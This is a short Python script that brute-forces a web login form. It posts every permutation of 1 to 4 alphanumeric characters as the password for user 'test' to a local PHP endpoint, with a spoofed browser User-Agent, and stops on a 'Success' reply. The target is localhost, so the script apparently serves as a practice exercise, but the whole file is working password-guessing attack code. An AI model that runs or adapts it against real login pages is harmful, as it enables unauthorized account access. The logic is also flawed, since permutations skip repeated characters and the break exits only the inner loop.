import requests
import itertools

matriz = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"

# make post request
def post(url,payload):
    headers = {
        "User-Agent": "Mozilla/5.0"
    }
    return requests.post(url,data=payload,headers=headers)

# create password with 1, 2, 3 and 4 characters
for size in range(1,5):
    for combination in itertools.permutations(matriz, size):
        password = "".join(combination)
        print("Trying password: "+password)
        response=post("http://localhost/flood/post.php",{
            "login": "test",
            "password": password
        })
        if response.text=="Success":
            print("Logged with password: "+password)
            break